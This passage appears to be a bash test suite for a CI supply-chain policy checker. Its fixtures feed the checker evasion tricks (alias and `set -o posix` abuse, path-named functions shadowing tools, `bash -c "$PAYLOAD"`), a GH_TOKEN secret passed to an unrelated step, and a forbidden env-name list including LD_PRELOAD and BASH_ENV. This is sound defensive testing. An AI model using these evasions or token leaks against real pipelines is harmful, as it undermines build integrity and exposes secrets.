    '  local m="$work/fxm"; rm -rf "$m"; mkdir -p "$m"; cp "$FX" "$m/f.txt"; cp "${BASH_SOURCE[0]}" "$m/t.sh"; chmod 644 "$m/f.txt"',
    "  [ -z \"$2\" ] || sed -i.bak \"$2\" \"$m/f.txt\"; [ -z \"$3\" ] || printf '%s\\n' \"${3//@FX@/\\$FX}\" >> \"$m/t.sh\"",
}
CALL = re.compile(r"^fxmut [a-z][a-z0-9]* '[^']*' '[^']*' \"[^\"$`\\]*\"$")      # a mutation call: the placeholder @FX@ only, never the variable
RUN_FIXTURES = (
    'run_fixtures() { # run_fixtures FILE : each record is one cfix + expm case\n'
    '  local name body tools verdict frag label d\n'
    "  while IFS=$'\\t' read -r name body tools verdict frag label; do\n"
    '    d=$(cfix "$name" "$body" "$tools"); expm "$verdict" "$d" "$frag" "$label"\n'
    '  done < "$1"\n'
    '}\n')
text = open(me, newline="").read()
assert RUN_FIXTURES in text and sum(1 for l in text.split("\n") if l.startswith("run_fixtures() {")) == 1, "run_fixtures is not exactly the reviewed function"
end = None
for n, l in enumerate(text.split("\n"), 1):
    if end is None and l == 'cat > "$work/fx-guard.py" <<\'PY\'': end = "PY"      # this heredoc is the one place that spells the names it looks for
    if end is not None:
        if l == end: end = None
        continue
    if WORD.search(l) and l not in ALLOWED and not CALL.match(l) and l not in RUN_FIXTURES.split("\n"):
        assert False, "line %d names the data file in a form that is not on the list: %s" % (n, l.strip())
    if CALL.match(l):
        assert "$FX" not in l, "line %d" % n
PY
if [ -f "$FX" ] && [ ! -x "$FX" ] && python3 "$work/fx-guard.py" "$FX" "${BASH_SOURCE[0]}"
then pass=$((pass + 1)); echo "ok   REQ-CHAIN-001-AC1 fixture texts are data: the fixture data file is six tab-separated fields per line, has no shebang and no execute bit, and the test only reads it"
else failn=$((failn + 1)); echo "FAIL REQ-CHAIN-001-AC1 the fixture data file is missing, executable, malformed, or the test runs it"
fi
# a record whose script text would do something if it were ever run is only ever judged: the sentinel is never created
printf 'rec_never_run\t$(touch "%s/ran")\\n`touch "%s/ran2"`\t[]\tcaught\t-\tnever run\n' "$work" "$work" > "$work/fx-sentinel.txt"
run_fixtures "$work/fx-sentinel.txt"
if [ ! -e "$work/ran" ] && [ ! -e "$work/ran2" ]; then pass=$((pass + 1)); echo "ok   REQ-CHAIN-001-AC1 a data record holding command substitutions is judged as text and never run"
else failn=$((failn + 1)); echo "FAIL REQ-CHAIN-001-AC1 a data record was run"; fi
run_fixtures "$FX"
# the guard must bite: an executable file, a shebang, a short record, and a test that sources, evaluates or runs the file are each refused
fxmut() { # fxmut LABEL FILE-SED TEST-APPEND : the guard against a mutated copy of the data file and of this test
  local m="$work/fxm"; rm -rf "$m"; mkdir -p "$m"; cp "$FX" "$m/f.txt"; cp "${BASH_SOURCE[0]}" "$m/t.sh"; chmod 644 "$m/f.txt"
  [ -z "$2" ] || sed -i.bak "$2" "$m/f.txt"; [ -z "$3" ] || printf '%s\n' "${3//@FX@/\$FX}" >> "$m/t.sh"
  [ "$1" != x ] || chmod 755 "$m/f.txt"
  fxg=$(grep -m1 '^if \[ -f "[$][F]X" \]' "${BASH_SOURCE[0]}"); fxg=${fxg#if }; fxg=${fxg//'${BASH_SOURCE[0]}'/$m/t.sh}      # the condition of the real guard above, run against the mutated copies
  case $fxg in *fx-guard.py*) ;; *) failn=$((failn + 1)); echo "FAIL REQ-CHAIN-001-AC1 the data-file guard was not found in this test: $4"; return ;; esac
  [ "$1" != o ] || { if FX="$m/f.txt" work="$work" bash -c "$fxg" > /dev/null 2>&1; then pass=$((pass + 1)); echo "ok   REQ-CHAIN-001-AC1 the data-file guard accepts $4"; else failn=$((failn + 1)); echo "FAIL REQ-CHAIN-001-AC1 the data-file guard refused $4"; fi; return; }
  if FX="$m/f.txt" work="$work" bash -c "$fxg" > /dev/null 2>&1; then failn=$((failn + 1)); echo "FAIL REQ-CHAIN-001-AC1 the data-file guard accepted: $4"
  else pass=$((pass + 1)); echo "ok   REQ-CHAIN-001-AC1 the data-file guard refuses $4"; fi
}
fxmut o '' '' "an unmodified copy of the data file and of this test (the control: the extracted guard condition runs)"
fxmut x '' '' "an executable data file"
TAB=$'\t'
fxmut s '1s/^/#!\/bin\/sh\'$'\n''/' '' "a data file that starts with a shebang"
fxmut f "1s/${TAB}[^${TAB}]*\$//" '' "a record with five fields"
fxmut a '' 'source "@FX@"' "a test that sources the data file"
fxmut b '' 'bash "@FX@"' "a test that runs the data file with bash"
fxmut c '' 'eval "$(cat "@FX@")"' "a test that evaluates the data file"
fxmut d '' 'bash < "@FX@"' "a test that feeds the data file to bash on stdin"
fxmut e '' 'bash < "@FX@" # data file' "the same with a trailing comment"
fxmut g '' 'source <(cat "@FX@") # data file' "a test that sources a process substitution of the data file"
fxmut h '' 'X=$(<"@FX@"); eval "$X" # data file' "a test that evaluates the data file's text"
fxmut i '' 'FX="@FX@"; bash < "@FX@"' "an assignment line with a second command after it"
fxmut j '' 'if [ -f "@FX@" ]; then bash < "@FX@"; fi' "a test line that starts like the guard call and runs the file"
fxmut k '' 'run_fixtures "@FX@"; bash < "@FX@"' "a run_fixtures call with a second command"
fxmut l '3s/\t[^\t]*\t/\t\t/' '' "a record with an empty tools field"
fxmut m '' '# the file @FX@ is only ever read' "a comment that names the data file (a comment is not on the list)"
fxmut n '' 'run_fixtures() { eval "$1"; }' "a second definition of run_fixtures"
# round 15: the guard and the mutation copies name the running file by BASH_SOURCE[0], which a changed $0 (BASH_ARGV0, a wrapper that sources this test) cannot move
printf 'echo "$0|${BASH_SOURCE[0]}"\n' > "$work/srcmode.sh"
if [ "$(bash -c 'source "$1"' wrapper "$work/srcmode.sh")" = "wrapper|$work/srcmode.sh" ] \
  && [ "$(grep -cE 'fx-guard\.py" "[$][F]X" "[$]\{BASH_SOURCE\[0\]\}"' "${BASH_SOURCE[0]}")" = 2 ] \
  && [ "$(grep -cE 'cp "[$]\{BASH_SOURCE\[0\]\}" "[$]m/t\.sh"' "${BASH_SOURCE[0]}")" = 2 ] \
  && [ "$(grep -cE 'cp "[$]0" "[$]m/t\.sh"' "${BASH_SOURCE[0]}")" = 0 ]
then pass=$((pass + 1)); echo "ok   REQ-CHAIN-001-AC1 the guard call and the mutation copies take the running file from BASH_SOURCE[0], not from \$0 (a sourcing wrapper changes \$0 and not BASH_SOURCE)"
else failn=$((failn + 1)); echo "FAIL REQ-CHAIN-001-AC1 the guard call or a mutation copy takes the running file from \$0"; fi
d=$(cfix fo_bare_sed 'sed -f archive/vi' '["sed"]'); expm caught "$d" 'by a path' "operand rule, bare: sed -f archive/vi is refused"
d=$(cfix fo_fixed_sed '/usr/bin/sed -f archive/vi' '["sed"]'); expm caught "$d" 'by a path' "operand rule, fixed path: /usr/bin/sed -f archive/vi is refused"
d=$(cfix fo_fixed_at '/usr/bin/at -f archive/vi now' '["at"]'); expm caught "$d" 'by a path' "operand rule, fixed path: /usr/bin/at -f archive/vi is refused"
d=$(cfix fo_assign 'X=1 /usr/bin/sed -f archive/vi' '["sed"]'); expm caught "$d" 'by a path' "operand rule, fixed path after an assignment"
d=$(cfix fo_subst 'x=$(/usr/bin/sed -f archive/vi)' '["sed"]'); expm caught "$d" 'by a path' "operand rule, fixed path in a command substitution"
d=$(cfix fa_py_plain 'python3 bin/build-apk.sh archive/vi' '["python3"]' '["bin/build-apk.sh"]'); expm ok "$d" - "script arguments: a deny-class path after the listed script is the script's own argument (no flags)"
d=$(cfix fa_py_flags 'python3 -I -B bin/build-apk.sh archive/vi' '["python3"]' '["bin/build-apk.sh"]'); expm ok "$d" - "script arguments: the same after -I -B"
d=$(cfix fa_py_fixed '/usr/bin/python3 -I -B bin/build-apk.sh archive/go' '["python3"]' '["bin/build-apk.sh"]'); expm ok "$d" - "script arguments: the same by the fixed path"
d=$(cfix fa_py_bad 'python3 -I -B -c pass archive/vi' '["python3"]' '["bin/build-apk.sh"]'); expm caught "$d" 'handed' "script arguments: -c after the flags is still refused"
d=$(cfix ff_def2 'function /bin/rm { :; }\n/bin/rm -rf x' '["rm"]'); expm caught "$d" 'function' "function /bin/rm { } is refused"
d=$(cfix ff_def3 '/usr/local/bin/crane () { :; }' '["crane"]'); expm caught "$d" 'function' "a path-named function with a space before the parentheses is refused"
# round 2 of the seats (433, seat B): a path-named function definition in ANY command position (after (, else, !, $(, case ...), until) is refused
# ANSI-C / locale quoting decodes differently in bash than in the judge's lexer: a fixed-path command written that way is refused
# round 3 of the seats (433, seat B): ANY body after /NAME () is a definition (select, a newline before the body, a body keyword nobody listed): refused fail-closed
d=$(cfix ff_select_nl '/usr/bin/tar()\nselect x in a; do :; done' '["tar"]'); expm caught "$d" 'function' "path-named function with a newline before a select body: refused"
# round 3 of the seats (433, seat A): the check must not depend on comment stripping, which can diverge from bash (a '#' line inside a quote that spans lines; an ANSI-C escaped quote)
# round 4 of the seats (433, seat B): bash accepts comments and blank lines between "()" and the body of a function; a path-named definition written that way is refused too
# round 5 of the seats (433, seat A): an alias can give a function the name of a fixed-path program; aliases are refused in a listed script (none uses one)
d=$(cfix al_2 'BASH_ALIASES[x]=y' '[]'); expm caught "$d" 'alias' "an assignment to BASH_ALIASES: refused"
d=$(cfix al_3 'echo ok\nalias fn="function "' '[]'); expm caught "$d" 'alias' "the alias builtin at the start of a line: refused"
d=$(cfix al_4 'unalias -a' '[]'); expm caught "$d" 'alias' "unalias: refused"
d=$(cfix al_6 'shopt -s expand_"aliases"\n\\alias x=y' '[]'); expm caught "$d" 'alias' "a backslash before alias and a quoted expand_aliases: refused (seat B round 6)"
d=$(cfix al_7 "shopt -s expand_\\\\aliases\n'alias' x=y" '[]'); expm caught "$d" 'alias' "an escaped expand_aliases and a single-quoted alias: refused"
d=$(cfix al_8 '"alias" x=y' '[]'); expm caught "$d" 'alias' "a double-quoted alias command word: refused"
d=$(cfix al_9 'al'"'"''"'"'ias x=y' '[]'); expm caught "$d" 'alias' "an alias word split by empty quotes: refused"
d=$(cfix al_10 "\$'\\\\x61lias' x=y" '[]'); expm caught "$d" 'alias' "an ANSI-C quoted alias command word (hex escape): refused"
d=$(cfix al_11 "shopt -s expand_al''iases\nx() { :; }" '[]'); expm caught "$d" 'alias' "expand_aliases split by empty quotes: refused (seat A round 6)"
d=$(cfix al_12 "declare BASH_AL''IASES[x]=y" '[]'); expm caught "$d" 'alias' "BASH_ALIASES split by empty quotes: refused"
d=$(cfix al_13 'o=expand_aliases\nshopt -s $o' '[]'); expm caught "$d" 'shopt' "shopt handed a variable (it could name expand_aliases): refused"
d=$(cfix al_14 'shopt -s nullglob\nshopt -u nullglob' '[]'); expm ok "$d" - "shopt -s/-u nullglob stays accepted (real scripts use it)"
d=$(cfix al_15 'shopt -s nullglob expand_aliases' '[]'); expm caught "$d" 'shopt' "shopt with a second option name: refused"
# round 7 of the seats: the enablers (shopt, set -o posix, POSIXLY_CORRECT) are limited to a closed list and the text is read as bash reads it ($".." plain, $'\u61' 1-4 hex digits, substitutions that may be empty, a redirection ends a word)
d=$(cfix al_16 'shopt>/dev/null -s expand_al$()iases\nalias>/dev/null x=y' '[]'); expm caught "$d" 'alias' "shopt and alias with a redirection right after the word and an empty substitution inside the option name: refused (seat B round 7)"
d=$(cfix al_17 "\$'\\\\u61lias'>/dev/null x=y" '[]'); expm caught "$d" 'alias' "alias written with a short \\u escape: refused"
d=$(cfix al_18 '$"shopt" -s expand_$"aliases"\n$"alias" x=y' '[]'); expm caught "$d" 'alias' "locale-quoted shopt and alias: refused (seat A round 7)"
d=$(cfix al_19 'set -o posix\nx=1' '[]'); expm caught "$d" 'set -o posix' "set -o posix (POSIX mode expands aliases): refused"
d=$(cfix al_20 'set -o "$m"' '[]'); expm caught "$d" 'set' "set -o with a variable: refused"
d=$(cfix al_21 'POSIXLY_CORRECT=1 true' '[]'); expm caught "$d" 'POSIXLY_CORRECT' "POSIXLY_CORRECT: refused"
d=$(cfix al_22 'set -euo pipefail\nset +e -uo pipefail\nset -eo pipefail\nset -- $a\nset +e; x=1; set -e' '[]'); expm ok "$d" - "the set forms real scripts use are accepted"
d=$(cfix al_23 'o=expand_; o+=aliases\n>/dev/null shopt -s "$o"' '[]'); expm caught "$d" 'shopt' "a redirection before shopt, the option built at run time: refused (seat B round 8)"
d=$(cfix al_24 '2>/dev/null set -o posix\nx=1 </dev/null shopt -s "$o"' '[]'); expm caught "$d" 'harmless' "a redirection or assignment before set/shopt: refused"
d=$(cfix al_25 'time -p set -o posix' '[]'); expm caught "$d" 'set -o posix' "time -p before set -o posix: refused"
d=$(cfix al_26 'echo x | { cat; } ; trap "shopt -s $o" DEBUG' '[]'); expm caught "$d" 'shopt' "shopt inside a trap string: refused (the word is not a plain command)"
d=$(cfix al_27 '>/dev/null shopt -s nullglob\nshopt -s nullglob' '[]'); expm ok "$d" - "a redirection before an allowed shopt use is accepted"
# round 9 of the seats (433, both seats): a blank after a redirection operator, >|, <<<, +=, a quoted assignment value before `set -o posix` hid it from the prefix pattern; the count backstop refuses every set -o / shopt that is not a plain closed-list command
d=$(cfix al_28 '> /dev/null set -o posix' '[]'); expm caught "$d" 'set -o' "a blank after the redirection operator before set -o posix: refused (backstop by count)"
d=$(cfix al_29 'x+=1 set -o posix\n>| f set -o posix\n<<< x set -o posix' '[]'); expm caught "$d" 'set -o' "+=, >| and <<< prefixes before set -o posix: refused"
d=$(cfix al_30 'x="a b" set -o posix' '[]'); expm caught "$d" 'set -o' "a quoted assignment value with a blank before set -o posix: refused"
d=$(cfix al_31 'm=pos; m+=ix\n> /dev/null set -o "$m"' '[]'); expm caught "$d" 'set -o' "set -o handed a run-time option behind a spaced redirection: refused"
d=$(cfix al_32 '# Only set -eo pipefail is set here' '[]'); expm caught "$d" 'set -o' "prose that says set -eo pipefail is refused too (fail-closed: reword the comment)"
d=$(cfix al_34 '> /dev/null unalias -a\nBASH_ALIASES=()' '[]'); expm caught "$d" 'alias' "unalias and BASH_ALIASES behind a prefix: refused (whole-word search, no prefix gate)"
# round 10 of the seats (433, both seats): `set -e -o posix` (a plain flag before a separate -o) behind an unparsed prefix hid from the count; the count is now every whole-word set followed by an option word, no option-shape to guess
d=$(cfix al_35 '> /dev/null set -e -o posix' '[]'); expm caught "$d" 'set' "a plain flag before a separate -o posix behind a spaced redirection: refused"
d=$(cfix al_36 'x="a b" set -e -o posix\nx+=1 set +e -o posix\n2> /dev/null set -eu -o posix' '[]'); expm caught "$d" 'set' "a flag before -o behind a quoted assignment, +=, a spaced fd redirection: refused"
d=$(cfix al_37 '>| f set -u -o posix\n<<< x set -e -o posix\n> /dev/null set -e +o posix' '[]'); expm caught "$d" 'set' ">|, <<< and +o forms behind a prefix: refused"
d=$(cfix al_38 '> /dev/null set -oposix\n> /dev/null set -x' '[]'); expm caught "$d" 'set' "any set with an option word behind an unparsed prefix is refused whatever its shape"
d=$(cfix al_39 '# under `set -e`, a failure' '[]'); expm caught "$d" 'set' "prose naming set -e is refused too (reword the comment)"
# design 4 (advisor ruling Oct 17, after rounds 9-11): any whole word set anywhere in a listed script is refused unless it follows a command delimiter and only closed-list arguments come before a terminator (an anchored whitelist, no shape to guess)
d=$(cfix st_1 '> /dev/null set 2>/dev/null -o posix' '[]'); expm caught "$d" 'set 2>/dev/null -o posix' "round 11: a redirection between set and its option word: refused"
d=$(cfix st_2 'x+=1 set >&2 -o posix\n> /dev/null set {fd}>/dev/null -o posix\n<<< x set 2>&1 -o posix\n>| f set >|g -o posix' '[]'); expm caught "$d" 'set' "round 11: prefixes with a redirection after set: refused"
d=$(cfix st_3 'x=1 set -e -o pipefail' '[]'); expm caught "$d" 'set -e -o pipefail' "an assignment before even a harmless set is refused (the anchored form allows nothing before set but a delimiter)"
d=$(cfix st_4 'echo a; set -e -o pipefail; echo b\nif x; then set +e; fi\n{ set -u; }\n( set -e )' '[]'); expm ok "$d" - "set after ; then { ( at line start with closed arguments: accepted"
d=$(cfix st_5 'echo "FOO is not set"' '[]'); expm caught "$d" 'set' "prose or a message with the word set is refused (reword it)"
d=$(cfix st_6 'set' '[]'); expm ok "$d" - "a bare set command (prints variables) is accepted"
d=$(cfix st_7 'set -e -- -o posix\nset -- $a $b' '[]'); expm ok "$d" - "set -- and what follows is positional arguments: accepted"
d=$(cfix st_8 'set -- a >/dev/null' '[]'); expm caught "$d" 'set' "a redirection after set -- is not in the closed form: refused"
d=$(cfix st_9 'set -o posix' '[]'); expm caught "$d" 'set -o posix' "round 9: the plain POSIX-mode form: refused"
d=$(cfix st_10 'set -e -o posix' '[]'); expm caught "$d" 'set -e -o posix' "round 10: a plain flag before a separate -o posix: refused"
d=$(cfix st_11 'set -e   # keep going\nset +e -uo pipefail' '[]'); expm ok "$d" - "a trailing comment after the closed arguments is accepted"
# round 12 (seat B), defence in depth: bash rejects a quoted or backslashed function name, but the judge also reads the quote-resolved view so the refusal does not depend on that
d=$(cfix al_5 '# the product-and-alias-scoped decision' '[]'); expm ok "$d" - "the word alias inside a hyphenated word (as in a comment) is no alias command (a bare word alias is refused even in prose: fail-closed)"
d=$(cfix ff_text '# the (connect)/sendto()/sendmsg() calls are traced' '[]'); expm ok "$d" - "a COMMENT that merely looks like a path with parentheses is no function definition (comments are not code)"
d=$(cfix ff_text_str 'echo "see /sendto() here"' '[]'); expm ok "$d" - "a string holding an absolute-path word and () but no function body is no definition (bash would not accept it as one)"
d=$(cfix ff_call 'f() { /usr/bin/mktemp -d x; }\n( f )' '["mktemp"]'); expm ok "$d" - "a call of a fixed-path tool inside a subshell is accepted"
d=$(cfix ff_def4 'f() { /usr/bin/mktemp -d x; }\nf' '["mktemp"]'); expm ok "$d" - "an ordinary function that calls a fixed-path tool is accepted"
d=$(cfix c_unl 'bash bin/unlisted.sh' '["bash"]'); expm caught "$d" 'unlisted.sh' "argument naming an unlisted script (bash bin/unlisted.sh) stays refused"
d=$(cfix c_src 'source bin/unlisted.sh'); expm caught "$d" 'unlisted.sh' "argument naming an unlisted script (source form) stays refused"
d=$(cfix c_arg_ext 'echo bin/unlisted.sh'); expm caught "$d" 'unlisted.sh' "argument naming an unlisted script by extension stays refused"
d=$(cfix c_exists 'echo archive/go'); mkdir -p "$d/archive"; printf '#!/bin/sh\n' > "$d/archive/go"; chmod +x "$d/archive/go"; expm caught "$d" 'archive/go' "argument naming an existing executable unlisted file (archive/go) stays refused by the script rule"
d=$(mk c_py); setfile "$d" bin/tool.py '#!/usr/bin/env python3\nimport subprocess\nX = "/usr/bin/git"\n'; edit_spec "$d" 'rows["bin/tool.py"]={"path":"bin/tool.py","tools":[],"signs":False,"runs":[]}'; expm caught "$d" 'by a path' "python listed script: a command named by a path (/usr/bin/git) is still refused as before"


# ---- PR 1b round 1: ambient leak (1), forbidden-name class (2), whole-command exception text (3), fail-closed executed paths (4), reviewed pinned step (5),
# duplicate JSON keys (6), reads_env outside comments (7), three invocations through runs (8)
# (3) the recorded text of a launcher / evaluator / script-name finding at a command position is the WHOLE simple command
d=$(wfix w_p1 'timeout 540 bash -c "$PAYLOAD"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"].append({"rule":"launcher","text":"timeout 540","why":"x"})'; expm caught "$d" 'launches another program' "round-1 (3): timeout 540 bash -c \"\$PAYLOAD\" is a finding although an entry says timeout 540 (the entry text must be the whole command)"
d=$(wfix w_p2 'bash -c "$PAYLOAD"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"].append({"rule":"script-name","text":"bash -c","why":"x"})'; expm caught "$d" 'handed' "round-1 (3): bash -c \"\$PAYLOAD\" is a finding although an entry says bash -c"
d=$(wfix w_p3 'eval echo "$PAYLOAD"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("eval"); rows["bin/witnessed.sh"]["exceptions"].append({"rule":"evaluator","text":"eval echo","why":"x"})'; expm caught "$d" 'launches another program' "round-1 (3): eval echo \"\$PAYLOAD\" is a finding although an entry says eval echo"
d=$(wfix w_ok 'exec bash "$@"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec"); rows["bin/witnessed.sh"]["exceptions"].append({"rule":"launcher","text":"exec bash \"$@\"","why":"REQ-CHAIN-004-AC2"})'; expm ok "$d" - "round-1 (3): exec bash \"\$@\" is admitted by an entry whose text is the whole command"
d=$(wfix w_tail 'exec bash "$@" extra\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec"); rows["bin/witnessed.sh"]["exceptions"].append({"rule":"launcher","text":"exec bash \"$@\"","why":"REQ-CHAIN-004-AC2"})'; expm caught "$d" 'launches another program' "round-1 (3): exec bash \"\$@\" extra is not admitted by the entry for exec bash \"\$@\""
d=$(wfix w_semi 'exec bash "$@"; echo hi\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec"); rows["bin/witnessed.sh"]["exceptions"].append({"rule":"launcher","text":"exec bash \"$@\"","why":"x"})'; expm ok "$d" - "round-1 (3): the command text ends at ; (the entry text is the command alone)"
d=$(wfix w_paren '(exec bash "$@")\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec"); rows["bin/witnessed.sh"]["exceptions"].append({"rule":"launcher","text":"exec bash \"$@\"","why":"x"})'; expm ok "$d" - "round-1 (3): the command text ends at a closing parenthesis"
d=$(wfix w_cont 'exec bash \\\n  "$@"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec"); rows["bin/witnessed.sh"]["exceptions"].append({"rule":"launcher","text":"exec bash   \"$@\"","why":"x"})'; expm ok "$d" - "round-1 (3): a command split by a backslash-newline is named by its joined text (bash joins it with nothing inserted)"
d=$(wfix w_procsub 'exec witness run --step s --signer-fulcio-token-path <(printf %s "$t") -o out -- bash "$@"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec"); rows["bin/witnessed.sh"]["exceptions"] += [{"rule":"launcher","text":"exec witness run --step s --signer-fulcio-token-path <(printf %s \"$t\") -o out -- bash \"$@\"","why":"x"},{"rule":"witness-target","text":"bash \"$@\"","why":"x"}]'; expm ok "$d" - "round-1 (3): a command with a process substitution <( ) is one command (the parenthesis inside it does not end it)"
# (1) the ambient leak
d=$(afix z_leak1); printf 'jobs:\n  j:\n    steps:\n      - name: other\n        env:\n          GH_TOKEN: ${{ secrets.PAT }}\n        run: bash bin/build-stage.sh apk "$GH_TOKEN"\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'ambient only for' "round-1 (1): GH_TOKEN with a secret in a step running an UNRELATED listed script, with a whole read, is refused"
d=$(afix z_leak2); printf 'jobs:\n  j:\n    steps:\n      - name: other\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/build-stage.sh apk "$GH_TOKEN"\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'ambient only for' "round-1 (1): a whole read of an ambient name in a step that does not reach its script is an error"
d=$(afix z_leak3); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ secrets.PAT }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh "$GH_TOKEN"\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'plain expression' "round-1 (1): the reaching step with a secret value is refused even when the run line reads the name whole"
d=$(afix z_val1); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ inputs.tok }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"; expm ok "$d" - "round-1 (1): control: an inputs.X value in the reaching step is accepted"
d=$(afix z_val2); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ matrix.k }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"; expm ok "$d" - "round-1 (1): control: a matrix.X value in the reaching step is accepted"
d=$(afix z_val3); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ needs.a.outputs.b }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'plain expression' "round-1 (1): a needs.X.outputs.Y value is not a plain expression"
d=$(afix z_ord); printf 'jobs:\n  j:\n    steps:\n      - name: other\n        env:\n          V: x\n        run: bash bin/build-stage.sh apk "$V"\n' > "$d/.github/workflows/stage-verify.yml"; expm ok "$d" - "round-1 (1): control: an ordinary env_names name read whole in an unrelated step is accepted"
# (2) the forbidden class, by shape
for nm in GITHUB_1 RUNNER_2 NODE_3 GITHUB_ RUNNER_x path Path ld_preload LD_PRELOAD1 PYTHON3 PYTHONPATH_ BASH_FUNC_x github_token bash_env Env ps4 NODE_OPTIONS2 GIT_DIR1 lc_all; do
  d=$(afix "f_$nm"); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          %s: x\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh "$%s"\n' "$nm" "$nm" > "$d/.github/workflows/stage-verify.yml"
  expm caught "$d" 'never allowed' "round-1 (2): the env name $nm is forbidden in an ordinary step env"
  d=$(afix "g_$nm"); printf '[{"name":"%s","script":"bin/read-token.py","why":"x"}]' "$nm" > "$d/.ambient.json"; edit_spec "$d" 'rows["bin/read-token.py"]["reads_env"]=["'"$nm"'"]'
  printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          %s: x\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' "$nm" > "$d/.github/workflows/stage-verify.yml"
  expm caught "$d" 'ambient_env' "round-1 (2): the env name $nm is refused as an ambient_env entry (and in the step)"
done
for nm in GITHUB_1 RUNNER_2 NODE_3; do
  d=$(mk "h_$nm"); printf '["DIGESTS","V","X1","%s"]' "$nm" > "$d/.envnames.json"; gen "$d"; expm caught "$d" 'env_names' "round-1 (2): $nm in the closed env_names list is refused"
done
# (4) fail closed: a path-like word with a deny-class last component is refused wherever it is (or may be) executed
pc() { # pc NAME 'script lines' [tools-json] [runs-json] : refused with "by a path"
  local d; d=$(cfix "$1" "$2" "${3:-[]}" "${4:-[]}"); expm caught "$d" 'by a path' "round-1 (4): $2 is refused (a deny-class path that may be executed)"; }
po() { local d; d=$(cfix "$1" "$2" "${3:-[]}" "${4:-[]}"); expm ok "$d" - "round-1 (4): control: $2 is admitted (a data operand)"; }
pc q_redir1 '> out dist/sed -c x'
pc q_redir2 '2>&1 dist/sed x'
pc q_redir3 '< in dist/sed'
pc q_assign 'FOO=1 dist/sed'
pc q_find1 'find . -exec dist/sed {} \;' '["find"]'
pc q_find2 'find . -exec dist/sed {} +' '["find"]'
pc q_find3 'find . -execdir dist/sed {} +' '["find"]'
pc q_find4 'find . -ok dist/sed {} \;' '["find"]'
pc q_find5 'find . -exec archive/awk {} +' '["find"]'
pc q_xargs 'xargs dist/sed'
pc q_trap "trap 'dist/sed' EXIT" '["trap"]'
pc q_env 'env dist/sed x'
pc q_command 'command dist/sed x'
pc q_nohup 'nohup dist/sed x'
pc q_time 'time dist/sed x'
pc q_bashc "bash -c 'dist/sed x'" '["bash"]'
pc q_eval 'eval dist/sed'
pc q_heredoc 'bash <<EOF\ndist/sed x\nEOF' '["bash"]'
pc q_echoredir 'echo a > dist/sed x; > o dist/awk'
pc q_taropt 'tar --use-compress-program dist/sed -cf x y' '["tar"]'
pc q_for 'for f in archive/go; do :; done'
po q_ok_cp 'cp x archive/go'
po q_ok_echo 'echo --go-archive archive/go'
po q_ok_ls 'ls dist/sed'
po q_ok_mv 'mv a archive/awk'
po q_ok_sha 'sha256sum archive/go'
po q_ok_test '[ -f archive/go ]'
po q_ok_test2 'test -x dist/sed'
po q_ok_tar 'tar -cf x archive/go' '["tar"]'
po q_ok_interp 'bash bin/build-apk.sh --go-archive archive/go' '["bash"]' '["bin/build-apk.sh"]'
po q_ok_listed './bin/build-apk.sh --go-archive archive/go' '[]' '["bin/build-apk.sh"]'
# (8) repeated invocations of a listed script belong in `runs`, not in exceptions
d=$(cfix r_three './bin/build-apk.sh a\n./bin/build-apk.sh b\n./bin/build-apk.sh c' '[]' '["bin/build-apk.sh"]'); expm ok "$d" - "round-1 (8): the same listed script invoked three times is admitted through one runs row, no exception"
d=$(cfix r_three2 'bash bin/build-apk.sh a\nbash bin/build-apk.sh b\nbash bin/build-apk.sh c' '["bash"]' '["bin/build-apk.sh"]'); expm ok "$d" - "round-1 (8): bash LISTED three times is admitted through one runs row, no exception"
d=$(cfix r_three3 './bin/build-apk.sh a\n./bin/build-apk.sh b\n./bin/build-apk.sh c'); expm caught "$d" 'build-apk.sh' "round-1 (8): the same three invocations without the runs row are refused"
# (5) the reviewed pinned step
DG='echo "digests=$(jq -c . digests.json)" >> "$GITHUB_OUTPUT"'
export DG
yrep() { # yrep DIR OLD NEW : replace one text in the pinned-step file (release.yml)
  python3 -c 'import sys;p=sys.argv[1]+"/.github/workflows/release.yml";t=open(p).read();assert sys.argv[2] in t;open(p,"w").write(t.replace(sys.argv[2],sys.argv[3],1))' "$@"; }
pfix() { # pfix NAME : a stage file with the AC2 digests step and its pinned_steps entry (the one ratified tuple)
  local d; d=$(mk "$1")
  printf '  build-assemble:\n    runs-on: ubuntu-24.04\n    steps:\n      - id: digests\n        name: expose digests.json as the stage output\n        run: %s\n' "$DG" >> "$d/.github/workflows/release.yml"
  python3 -c 'import json,os,sys;json.dump([{"file":".github/workflows/release.yml","job":"build-assemble","id":"digests","run":os.environ["DG"],"why":"REQ-CHAIN-004-AC2"}],open(sys.argv[1]+"/.pinned.json","w"))' "$d"
  gen "$d"; echo "$d"
}
